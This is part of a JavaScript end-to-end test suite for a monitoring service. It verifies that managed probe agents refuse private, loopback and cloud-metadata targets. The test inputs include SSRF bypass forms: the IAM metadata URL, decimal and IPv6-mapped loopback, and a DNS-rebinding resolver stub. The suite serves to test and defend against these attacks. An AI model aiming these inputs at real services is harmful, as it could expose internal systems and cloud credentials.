      WHERE cl.check_id = ? AND l.kind = 'managed'`).get(allPriv.j && allPriv.j.id)).c === 0, JSON.stringify(allPins));
  // The MCP tool is the other door a check comes in through. It used to write
  // NO location rows — "anywhere" to the scheduler, i.e. every booked managed
  // node — so the route's rule above was simply not asked there.
  const mcpAdd = require('./src/mcp/tools').TOOLS.find((t) => t.name === 'opscat_add_check');
  const mcpP = { orgId: ACME, org: { plan: 'enterprise' }, user: { id: null }, clientId: 'e2e' };
  const mcpPriv = await mcpAdd.handler({ type: 'tcp', target: '10.0.0.7:5432' }, mcpP);
  const mcpPrivId = mcpPriv.structuredContent && mcpPriv.structuredContent.id;
  const mcpPrivPins = mcpPrivId ? await pinsOf(mcpPrivId) : [];
  chk('a private check created over MCP runs on the org\'s own agents', mcpPrivPins.includes(Number(locId)),
    JSON.stringify(mcpPrivPins));
  chk('…and on no managed one', mcpPrivPins.length > 0 && !mcpPrivPins.includes(Number(mgId)), JSON.stringify(mcpPrivPins));
  const mcpPub = await mcpAdd.handler({ type: 'http', target: 'status.example.com/health' }, mcpP);
  const mcpPubId = mcpPub.structuredContent && mcpPub.structuredContent.id;
  const mcpPubPins = mcpPubId ? await pinsOf(mcpPubId) : [];
  chk('a public check created over MCP is written out as explicit rows, managed included',
    mcpPubPins.includes(Number(locId)) && mcpPubPins.includes(Number(mgId)), JSON.stringify(mcpPubPins));
  chk('…and its target is stored canonical, as the console stores it',
    !!mcpPubId && /^https:\/\/status\.example\.com\/health$/.test((await q.prepare(
      'SELECT target FROM synthetic_checks WHERE id = ?').get(mcpPubId)).target));
  const pubOnMg = await call(lead, 'POST', '/api/synthetics/checks',
    { type: 'tcp', target: 'public.example:443', locationIds: [mgId] });
  chk('a public target on a managed location is untouched', pubOnMg.status === 200);

  const toPriv = await call(lead, 'PATCH', `/api/synthetics/checks/${pubOnMg.j.id}`, { target: '10.9.8.7:443' });
  chk('an EDIT that makes a managed check private is refused', toPriv.status === 400, JSON.stringify(toPriv.j));
  chk('…and the target stayed what it was', (await q.prepare(
    'SELECT target FROM synthetic_checks WHERE id = ?').get(pubOnMg.j.id)).target === 'public.example:443');
  const addMg = await call(lead, 'PATCH', `/api/synthetics/checks/${ownPriv.j.id}`, { locationIds: [locId, mgId] });
  chk('an EDIT that adds a managed location to a private check is refused', addMg.status === 400);
  chk('…and the assignment stayed what it was',
    JSON.stringify(await pinsOf(ownPriv.j.id)) === JSON.stringify([Number(locId)]));

  // A row that predates the rule (or came in through a path that writes no
  // location rows) — the work list and the report path have to hold on their own.
  const legacyTarget = 'http://169.254.169.254/latest/meta-data/iam/';
  const legacy = Number(await q.prepare(`INSERT INTO synthetic_checks
      (org_id, type, target, interval_s, timeout_ms, enabled, created_at)
    VALUES (?, 'http', ?, 60, 5000, 1, ?)`).insert(ACME, legacyTarget, now()));
  await q.prepare('INSERT INTO check_locations (check_id, location_id) VALUES (?, ?)').run(legacy, mgId);
  const disable = await call(lead, 'PATCH', `/api/synthetics/checks/${legacy}`, { enabled: false });
  chk('an unrelated edit of such a row is NOT locked by the rule (it can still be switched off)',
    disable.status === 200, JSON.stringify(disable.j));
  await call(lead, 'PATCH', `/api/synthetics/checks/${legacy}`, { enabled: true });

  // ── 17d. the work list a managed node is handed ────────────────────────────
  const resultsFor = async (checkId, locationId) => (await q.prepare(`SELECT ok, meta FROM synthetic_results
    WHERE check_id = ? AND location_id = ? ORDER BY ts`).all(checkId, locationId));
  const mgPull = await fetch(`${BASE}/v1/synthetics/checks`, { headers: { Authorization: `Bearer ${mgKey}` } });
  const mgList = await mgPull.json();
  chk('a managed location\'s work list says public-only',
    mgPull.headers.get('x-opscat-probe-scope') === 'public-only', String(mgPull.headers.get('x-opscat-probe-scope')));
  chk('…and does not carry the legacy private check', Array.isArray(mgList) && !mgList.some((c) => c.id === legacy));
  chk('…while a public check pinned there is still served', mgList.some((c) => c.id === pubOnMg.j.id));
  const withheldRows = await resultsFor(legacy, mgId);
  chk('the withheld check is recorded as FAILED on that location, so it does not just go quiet',
    withheldRows.length === 1 && withheldRows[0].ok === 0, JSON.stringify(withheldRows));
  chk('…with the reason', withheldRows.length === 1 && /private address/.test(String(withheldRows[0].meta)));
  await fetch(`${BASE}/v1/synthetics/checks`, { headers: { Authorization: `Bearer ${mgKey}` } });
  chk('…once per interval, not once per pull (a node pulls every 30 s)',
    (await resultsFor(legacy, mgId)).length === 1);

  const ownPull = await fetch(`${BASE}/v1/synthetics/checks`, { headers: { Authorization: `Bearer ${probeKey}` } });
  const ownList = await ownPull.json();
  chk('a tenant\'s OWN sensor is told nothing of the kind', ownPull.headers.get('x-opscat-probe-scope') === null);
  chk('…and still gets its private check', ownList.some((c) => c.id === ownPriv.j.id));

  // An agent older than 0.8.0 that cached the list before it changed: what it
  // found is not recorded, because the result IS the channel.
  const before = (await resultsFor(legacy, mgId)).length;
  const rep = await fetch(`${BASE}/v1/synthetics/report`, {
    method: 'POST', headers: { Authorization: `Bearer ${mgKey}`, 'Content-Type': 'application/json' },
    body: JSON.stringify({ results: [
      { checkId: legacy, ok: true, latencyMs: 1.2, meta: { status: 200 } },
      { checkId: pubOnMg.j.id, ok: true, latencyMs: 3.4, meta: {} },
    ] }),
  });
  const repJ = await rep.json().catch(() => null);
  chk('a managed node\'s result for a private target is dropped', !!repJ && repJ.accepted === 1, JSON.stringify(repJ));
  chk('…and left no row (absence, not just the count)', (await resultsFor(legacy, mgId)).length === before);
  chk('…while its result for a public check lands', (await resultsFor(pubOnMg.j.id, mgId)).length === 1);

  // ── 17e. the agent itself, as a real process ──────────────────────────────
  const hits = {};
  const target = http.createServer((req, res) => {
    hits[req.url] = (hits[req.url] || 0) + 1;
    if (req.url === '/t-redirect') {
      res.writeHead(302, { Location: `http://127.0.0.1:${landing.address().port}/landing` }); res.end(); return;
    }
    res.writeHead(200, { 'Content-Type': 'text/plain' }); res.end('ok');
  });
  const landing = http.createServer((req, res) => { hits[`landing${req.url}`] = (hits[`landing${req.url}`] || 0) + 1; res.end('x'); });
  let tcpConns = 0;
  const tcpStub = net.createServer((s) => { tcpConns += 1; s.destroy(); });
  let udpPackets = 0;
  const udpStub = dgram.createSocket('udp4');
  udpStub.on('message', () => { udpPackets += 1; });
  await Promise.all([
    new Promise((r) => target.listen(0, '127.0.0.1', r)),
    new Promise((r) => landing.listen(0, '127.0.0.1', r)),
    new Promise((r) => tcpStub.listen(0, '127.0.0.1', r)),
    new Promise((r) => udpStub.bind(0, '127.0.0.1', r)),
  ]);
  const HP = target.address().port;
  const TP = tcpStub.address().port;
  const UP = udpStub.address().port;

  // DNS for the agent under test, answered by a preload: the agent file is run
  // unmodified, and every lookup of a test name is LOGGED, so "one question per
  // probe" is something this file can count.
  const preload = path.join(tmp, 'e2e-dns-preload.js');
  fs.writeFileSync(preload, `'use strict';
const dns = require('dns');
const fs = require('fs');
const LOG = process.env.E2E_DNS_LOG;
let rebinds = 0;
function answer(name) {
  if (name === 'rebind.e2e.test') return rebinds++ === 0 ? ['192.0.2.10'] : ['127.0.0.1'];
  return { 'internal.e2e.test': ['127.0.0.1'], 'pub.e2e.test': ['192.0.2.10'],
    'mixed.e2e.test': ['192.0.2.10', '127.0.0.1'] }[name];
}
const toList = (a) => a.map((address) => ({ address, family: address.includes(':') ? 6 : 4 }));
const realLookup = dns.lookup;
dns.lookup = function (name, options, cb) {
  if (typeof options === 'function') { cb = options; options = {}; }
  if (typeof options === 'number') options = { family: options };
  const a = answer(name);
  if (!a) return realLookup.call(dns, name, options, cb);
  if (LOG) fs.appendFileSync(LOG, name + '\\n');
  const list = toList(a);
  process.nextTick(() => (options && options.all ? cb(null, list) : cb(null, list[0].address, list[0].family)));
  return undefined;
};
const realP = dns.promises.lookup;
dns.promises.lookup = async (name, options) => {
  const a = answer(name);
  if (!a) return realP.call(dns.promises, name, options);
  if (LOG) fs.appendFileSync(LOG, name + '\\n');
  const list = toList(a);
  return options && options.all ? list : list[0];
};
// The box's own resolver, for the dns check type.
const R = dns.promises.Resolver.prototype;
const real4 = R.resolve4;
R.resolve4 = function (name) {
  if (name === 'internal.e2e.test') return Promise.resolve(['10.1.2.3']);
  if (name === 'pub.e2e.test') return Promise.resolve(['192.0.2.10']);
  return real4.apply(this, arguments);
};
`);

  // One agent process against a control plane this harness hosts: the work list
  // it serves (with or without the server's scope header), the reports it gets.
  async function runAgent({ checks, env = {}, scope = null }) {
    const reports = new Map();
    const plane = http.createServer((req, res) => {
      if (req.method === 'GET' && req.url === '/v1/synthetics/checks') {
        const h = { 'Content-Type': 'application/json' };
        if (scope) h['X-OpsCat-Probe-Scope'] = scope;
        res.writeHead(200, h); res.end(JSON.stringify(checks)); return;
      }
      if (req.method === 'POST' && req.url === '/v1/synthetics/report') {
        let body = '';
        req.on('data', (c) => { body += c; });
        req.on('end', () => {
          try { for (const r of JSON.parse(body).results) reports.set(r.checkId, r); } catch { /* bad body */ }
          res.writeHead(200, { 'Content-Type': 'application/json' }); res.end('{"accepted":0}');
        });
        return;
      }
      res.writeHead(404); res.end();
    });
    await new Promise((r) => plane.listen(0, '127.0.0.1', r));
    const dnsLog = path.join(tmp, `dns-${Date.now()}-${Math.random().toString(36).slice(2)}.log`);
    const childEnv = {};
    for (const [k, v] of Object.entries(process.env)) if (!k.startsWith('OPSCAT_')) childEnv[k] = v;
    Object.assign(childEnv, { OPSCAT_URL: `http://127.0.0.1:${plane.address().port}`,
      OPSCAT_PROBE_KEY: 'ocs_' + '0'.repeat(48), E2E_DNS_LOG: dnsLog }, env);
    const child = spawn(process.execPath, ['-r', preload, AGENT, '--probe', '--no-auto-update'],
      { env: childEnv, stdio: ['ignore', 'ignore', 'pipe'] });
    let stderr = '';
    child.stderr.on('data', (d) => { stderr += d; });
    const deadline = Date.now() + 20000;
    while (reports.size < checks.length && Date.now() < deadline && child.exitCode === null) {
      // eslint-disable-next-line no-await-in-loop
      await sleep(100);
    }
    child.kill('SIGKILL');
    await new Promise((r) => plane.close(r));
    let dnsAsked = [];
    try { dnsAsked = fs.readFileSync(dnsLog, 'utf8').split('\n').filter(Boolean); } catch { /* none asked */ }
    return { reports, stderr, dnsAsked };
  }
  const C = (id, type, tgt) => ({ id, type, target: tgt, intervalS: 60, timeoutMs: 1000, userAgent: null });
  const err = (r) => (r && r.meta && r.meta.error) || '';
  const snapshot = () => ({ hits: JSON.stringify(hits), tcp: tcpConns, udp: udpPackets });

  const mChecks = [
    C(1, 'http', `http://127.0.0.1:${HP}/m-literal`),
    C(2, 'http', `http://internal.e2e.test:${HP}/m-name`),
    C(3, 'http', `http://localhost:${HP}/m-localhost`),
    C(4, 'http', `http://[::ffff:127.0.0.1]:${HP}/m-mapped`),
    C(5, 'http', `http://2130706433:${HP}/m-decimal`),
    C(6, 'tcp', `127.0.0.1:${TP}`),
    C(7, 'tcp', `internal.e2e.test:${TP}`),
    C(8, 'icmp', '169.254.169.254'),
    C(9, 'traceroute', 'internal.e2e.test'),
    C(10, 'dns', `x.e2e.test @ 127.0.0.1:${UP}`),
    C(11, 'dns', 'internal.e2e.test'),
    C(12, 'http', 'http://pub.e2e.test:9/'),
    C(13, 'tcp', 'pub.e2e.test:9'),
    C(14, 'http', `http://rebind.e2e.test:${HP}/m-rebind`),
    C(15, 'http', `http://mixed.e2e.test:${HP}/m-mixed`),
    C(16, 'dns', 'pub.e2e.test'),
    C(17, 'icmp', 'mixed.e2e.test'),
  ];
  const s0 = snapshot();
  const m = await runAgent({ checks: mChecks, env: { OPSCAT_PROBE_PUBLIC_ONLY: '1' } });
  const R = (id) => m.reports.get(id);
  chk('a managed agent reports every check — a refusal is a RESULT, not a skip',
    m.reports.size === mChecks.length, `${m.reports.size}/${mChecks.length} ${m.stderr.slice(-300)}`);
  const refusedIds = [1, 2, 3, 4, 5, 6, 7, 8, 9, 11, 15, 17];
  const notRefused = refusedIds.filter((id) => !(R(id) && R(id).ok === false && err(R(id)) === PRIVATE_REFUSED));
  chk('managed: every private target is reported failed with the reason',
    notRefused.length === 0, notRefused.map((id) => `${id}:${JSON.stringify(R(id))}`).join(' '));
  chk('…a literal loopback URL (1)', err(R(1)) === PRIVATE_REFUSED);
  chk('…a NAME that resolves to loopback (2)', err(R(2)) === PRIVATE_REFUSED);
  chk('…localhost, through the real resolver (3)', err(R(3)) === PRIVATE_REFUSED);
  chk('…an IPv4-mapped IPv6 literal (4)', err(R(4)) === PRIVATE_REFUSED);
  chk('…the decimal spelling of 127.0.0.1 (5)', err(R(5)) === PRIVATE_REFUSED);
  chk('…tcp to a literal and to a name (6, 7)', err(R(6)) === PRIVATE_REFUSED && err(R(7)) === PRIVATE_REFUSED);
  chk('…ping at the metadata service (8)', err(R(8)) === PRIVATE_REFUSED);
  chk('…traceroute to a private name (9)', err(R(9)) === PRIVATE_REFUSED);
  chk('…a name with one public and one private record (15, 17)',
    err(R(15)) === PRIVATE_REFUSED && err(R(17)) === PRIVATE_REFUSED);
  chk('…a dns query to a private resolver (10)', err(R(10)) === RESOLVER_REFUSED, JSON.stringify(R(10)));
  chk('…and the box\'s own resolver answering privately is not shown (11)',
    err(R(11)) === PRIVATE_REFUSED && !(R(11) && R(11).meta && R(11).meta.addresses), JSON.stringify(R(11)));
  const s1 = snapshot();
  chk('ABSENCE: the loopback http stub heard nothing from the managed agent', s1.hits === s0.hits, s1.hits);
  chk('ABSENCE: no tcp connection reached the stub', s1.tcp === s0.tcp, `${s1.tcp - s0.tcp}`);
  chk('ABSENCE: no datagram reached the private resolver', s1.udp === s0.udp, `${s1.udp - s0.udp}`);
  // "public runs": the answer is a public address, so the guard lets it through
  // to a connection attempt (TEST-NET routes nowhere — the error is a timeout or
  // an unreachable network, never the refusal).
  chk('managed: a name resolving to a PUBLIC address is probed, not refused (http, tcp)',
    !!R(12) && err(R(12)) !== PRIVATE_REFUSED && !!R(13) && err(R(13)) !== PRIVATE_REFUSED,
    `${JSON.stringify(R(12))} ${JSON.stringify(R(13))}`);
  chk('managed: a public dns answer is a passing check', !!R(16) && R(16).ok === true, JSON.stringify(R(16)));
  // The rebinding resolver answers public first and loopback second. An agent
  // that checks a name and then connects BY NAME asks twice and lands on the stub.
  chk('managed: one DNS question per probe — the connection uses the checked answer',
    m.dnsAsked.filter((n) => n === 'rebind.e2e.test').length === 1, m.dnsAsked.join(','));
  chk('…so the rebinding answer never reached the stub', !JSON.parse(s1.hits)['/m-rebind']);

  // The SERVER's word alone, for nodes provisioned before the env line existed.
  const s2 = snapshot();
  const h = await runAgent({ checks: [C(1, 'http', `http://127.0.0.1:${HP}/h-literal`),
    C(2, 'tcp', `internal.e2e.test:${TP}`)], scope: 'public-only' });
  chk('an agent with no env line obeys the work list\'s public-only header',
    err(h.reports.get(1)) === PRIVATE_REFUSED && err(h.reports.get(2)) === PRIVATE_REFUSED,
    `${JSON.stringify([...h.reports.values()])} ${h.stderr.slice(-300)}`);
  const s3 = snapshot();
  chk('…and nothing reached the stubs', s3.hits === s2.hits && s3.tcp === s2.tcp);

  // A tenant's own sensor: none of this applies — the LAN is what it is for.
  const t = await runAgent({ checks: [
    C(1, 'http', `http://127.0.0.1:${HP}/t-literal`),
    C(2, 'http', `http://internal.e2e.test:${HP}/t-name`),
    C(3, 'tcp', `127.0.0.1:${TP}`),
    C(4, 'dns', `x.e2e.test @ 127.0.0.1:${UP}`),
    C(5, 'http', `http://127.0.0.1:${HP}/t-redirect`),
    C(6, 'dns', 'internal.e2e.test'),
  ] });
  const T = (id) => t.reports.get(id);
  const after = JSON.parse(snapshot().hits);
  chk('tenant sensor: a private URL is probed and passes', !!T(1) && T(1).ok === true && after['/t-literal'] === 1,
    `${JSON.stringify(T(1))} ${t.stderr.slice(-300)}`);
  chk('tenant sensor: a private NAME too', !!T(2) && T(2).ok === true && after['/t-name'] === 1, JSON.stringify(T(2)));
  chk('tenant sensor: tcp to the LAN connects', !!T(3) && T(3).ok === true && tcpConns > s3.tcp, JSON.stringify(T(3)));
  chk('tenant sensor: a private resolver is asked', udpPackets > s3.udp, `${udpPackets - s3.udp}`);
  chk('tenant sensor: its own resolver\'s private answer is shown',
    !!T(6) && T(6).ok === true && JSON.stringify(T(6).meta.addresses) === '["10.1.2.3"]', JSON.stringify(T(6)));
  chk('a redirect counts as reachable', !!T(5) && T(5).ok === true && T(5).meta.status === 302, JSON.stringify(T(5)));
  chk('…and is NOT followed: the second hop never hears from the agent', !after['landing/landing'],
    JSON.stringify(after));

  await Promise.all([target, landing, tcpStub].map((srv) => new Promise((r) => srv.close(r))));
  udpStub.close();
}

main().catch((e) => { console.error(e); process.exit(1); });
